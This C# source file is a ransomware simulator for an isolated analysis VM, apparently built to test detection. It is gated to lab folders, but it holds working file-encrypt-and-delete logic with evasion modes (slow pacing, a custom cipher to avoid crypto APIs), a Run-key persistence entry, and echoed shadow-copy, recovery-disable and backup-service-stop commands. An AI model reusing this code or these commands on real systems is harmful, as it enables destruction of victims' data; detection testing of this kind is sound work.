// MalSight harmless ransomware simulator - for the isolated analysis VM only.
//
// What it does, and nothing else:
//   * refuses to run unless MalSight's lab marker file exists
//     (%USERPROFILE%\Documents\MalSightLab\MALSIGHT_LAB.txt);
//   * touches only files inside the three MalSightLab folders that MalSight
//     seeds into Documents, Desktop and Pictures before a detonation;
//   * encrypts each one with AES-256 (a random key that is never stored -
//     the VM is reverted after the run, so nothing is lost), writes
//     <name>.msenc and deletes the original - the most common ransomware
//     pattern;
//   * drops README_MALSIGHT_RESTORE.txt into every lab folder;
//   * PRINTS (does not run) a shadow-copy deletion command, so Sysmon records
//     the command line that real ransomware runs (T1490):
//     cmd.exe /c echo vssadmin delete shadows /all /quiet
//
// Modes (compile-time, because a detonated sample gets no arguments):
//   MODE_FULL          whole file encrypted
//   MODE_INTERMITTENT  every other 16-byte block (LockFile, BlackCat "dot pattern")
//   MODE_HEADONLY      first 4 KB only (BlackCat "head only")
// The three above write an encrypted copy and delete the original (class C of
// Scaife et al., CryptoDrop). Two more classes and three evasion modes:
//   MODE_CLASS_A       overwrite each file in place, then rename it
//   MODE_CLASS_B       move to a temporary name, encrypt there, move back
//   MODE_SLOW          one file every 1.5 s, to stay under burst detection
//   MODE_CUSTOM        a home-made cipher, no cryptography library (PromptLock
//                      uses SPECK instead of AES for the same reason)
//   MODE_CHAIN         the whole story: a worker child process does the
//                      encryption; the parent prints (never runs) service-stop
//                      and recovery commands, sets a Run key and the wallpaper
//                      value, looks up an AI service name, and writes and runs
//                      a script that only prints a line
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Security.Cryptography;
using System.Text;

static class MalSightRansomSimulator
{
    const string Lab = "MalSightLab";
    const string Extension = ".msenc";
    const string Note = "README_MALSIGHT_RESTORE.txt";
    const int MaxFiles = 500;

    static int Main(string[] args)
    {
        string profile = Environment.GetEnvironmentVariable("USERPROFILE");
        string marker = Path.Combine(profile, "Documents", Lab, "MALSIGHT_LAB.txt");
        if (!File.Exists(marker))
        {
            Console.WriteLine("MalSight lab not found - nothing to do.");
            return 1;
        }

#if MODE_CHAIN
        if (args.Length == 0)
        {
            foreach (string c in new string[] { "net stop VeeamBackupSvc", "net stop MSSQLSERVER", "sc stop VSS",
                     "taskkill /f /im sqlservr.exe", "vssadmin delete shadows /all /quiet", "bcdedit /set {default} recoveryenabled no" })
                Run("cmd.exe", "/c echo " + c);
            try { System.Net.Dns.GetHostEntry("api.openai.com"); } catch (Exception) { }
            string self = Process.GetCurrentProcess().MainModule.FileName;
            string script = Path.Combine(profile, "Documents", Lab, "generated_step.ps1");
            File.WriteAllText(script, "Write-Output 'MalSight lab: generated script, prints only'\r\n");
            Run("powershell.exe", "-NoProfile -ExecutionPolicy Bypass -File \"" + script + "\"");
            Run(self, "worker");
            Microsoft.Win32.Registry.SetValue(@"HKEY_CURRENT_USER\Control Panel\Desktop", "Wallpaper", @"C:\malsight\note.bmp");
            Microsoft.Win32.Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run", "MalSightLabSim", self);
            return 0;
        }
#elif !MODE_SLOW && !MODE_CLASS_A && !MODE_CLASS_B && !MODE_CUSTOM
        // T1490 as a command line only: echo prints the text, nothing is deleted.
        Run("cmd.exe", "/c echo vssadmin delete shadows /all /quiet");
#endif

        byte[] key = new byte[32];
        using (RandomNumberGenerator rng = RandomNumberGenerator.Create()) rng.GetBytes(key);

        int done = 0;
        foreach (string area in new string[] { "Documents", "Desktop", "Pictures" })
        {
            string root = Path.Combine(profile, area, Lab);
            if (!Directory.Exists(root)) continue;
            foreach (string folder in Folders(root))
            {
                List<string> files = new List<string>(Directory.GetFiles(folder));
                files.Sort(StringComparer.OrdinalIgnoreCase);
                foreach (string file in files)
                {
                    if (done >= MaxFiles) break;
                    string name = Path.GetFileName(file);
                    if (name == "MALSIGHT_LAB.txt" || name == Note || file.EndsWith(Extension)) continue;
                    try { Encrypt(file, key); done++; } catch (Exception) { }
#if MODE_SLOW
                    System.Threading.Thread.Sleep(1500);
#endif
                }
#if !MODE_SLOW
                File.WriteAllText(Path.Combine(folder, Note),
                    "MalSight ransomware SIMULATION in an isolated analysis VM.\r\n" +
                    "Your lab files were encrypted to test detection. Nothing real was harmed;\r\n" +
                    "the VM is reverted to a clean snapshot after this run.\r\n");
#endif
            }
        }
        Console.WriteLine("Simulated encryption of " + done + " lab files.");
        return 0;
    }

    static IEnumerable<string> Folders(string root)
    {
        List<string> all = new List<string>();
        all.Add(root);
        all.AddRange(Directory.GetDirectories(root, "*", SearchOption.AllDirectories));
        all.Sort(StringComparer.OrdinalIgnoreCase);
        return all;
    }

    static void Encrypt(string path, byte[] key)
    {
#if MODE_CLASS_B
        string moved = Path.Combine(Path.GetDirectoryName(path), Guid.NewGuid().ToString("N").Substring(0, 8) + ".tmp");
        File.Move(path, moved);
        string target = path; path = moved;
#endif
        byte[] data = File.ReadAllBytes(path);
#if MODE_CUSTOM
        byte[] stream = CustomStream(key, data.Length);
#else
        byte[] stream = KeyStream(key, data.Length);
#endif
#if MODE_INTERMITTENT
        for (int i = 0; i < data.Length; i++) if ((i / 16) % 2 == 0) data[i] ^= stream[i];
#elif MODE_HEADONLY
        for (int i = 0; i < Math.Min(4096, data.Length); i++) data[i] ^= stream[i];
#else
        for (int i = 0; i < data.Length; i++) data[i] ^= stream[i];
#endif
#if MODE_CLASS_A || MODE_CLASS_B
        using (FileStream s = new FileStream(path, FileMode.Open, FileAccess.Write)) s.Write(data, 0, data.Length);
#endif
#if MODE_CLASS_A
        File.Move(path, path + Extension);
#elif MODE_CLASS_B
        File.Move(path, target + Extension);
#else
        File.WriteAllBytes(path + Extension, data);
        File.Delete(path);
#endif
    }

    // A hand-written xorshift stream: random-looking output without any
    // cryptography library, so there is no crypto API call to detect.
    static byte[] CustomStream(byte[] key, int length)
    {
        ulong a = BitConverter.ToUInt64(key, 0) | 1, b = BitConverter.ToUInt64(key, 8) | 1;
        byte[] output = new byte[length];
        for (int i = 0; i < length; i++)
        {
            ulong x = a; a = b; x ^= x << 23; b = x ^ b ^ (x >> 17) ^ (b >> 26);
            output[i] = (byte)((a + b) >> 24);
        }
        return output;
    }

    // AES-256 in counter mode: encrypt successive counter blocks.
    static byte[] KeyStream(byte[] key, int length)
    {
        byte[] output = new byte[length + 16];
        using (Aes aes = Aes.Create())
        {
            aes.Key = key; aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.None;
            using (ICryptoTransform enc = aes.CreateEncryptor())
            {
                byte[] counter = new byte[16];
                for (long block = 0; block * 16 < length; block++)
                {
                    BitConverter.GetBytes(block).CopyTo(counter, 0);
                    enc.TransformBlock(counter, 0, 16, output, (int)(block * 16));
                }
            }
        }
        Array.Resize(ref output, length);
        return output;
    }

    static void Run(string exe, string args)
    {
        try
        {
            ProcessStartInfo info = new ProcessStartInfo(exe, args);
            info.UseShellExecute = false; info.CreateNoWindow = true;
            using (Process p = Process.Start(info)) p.WaitForExit(10000);
        }
        catch (Exception) { }
    }
}
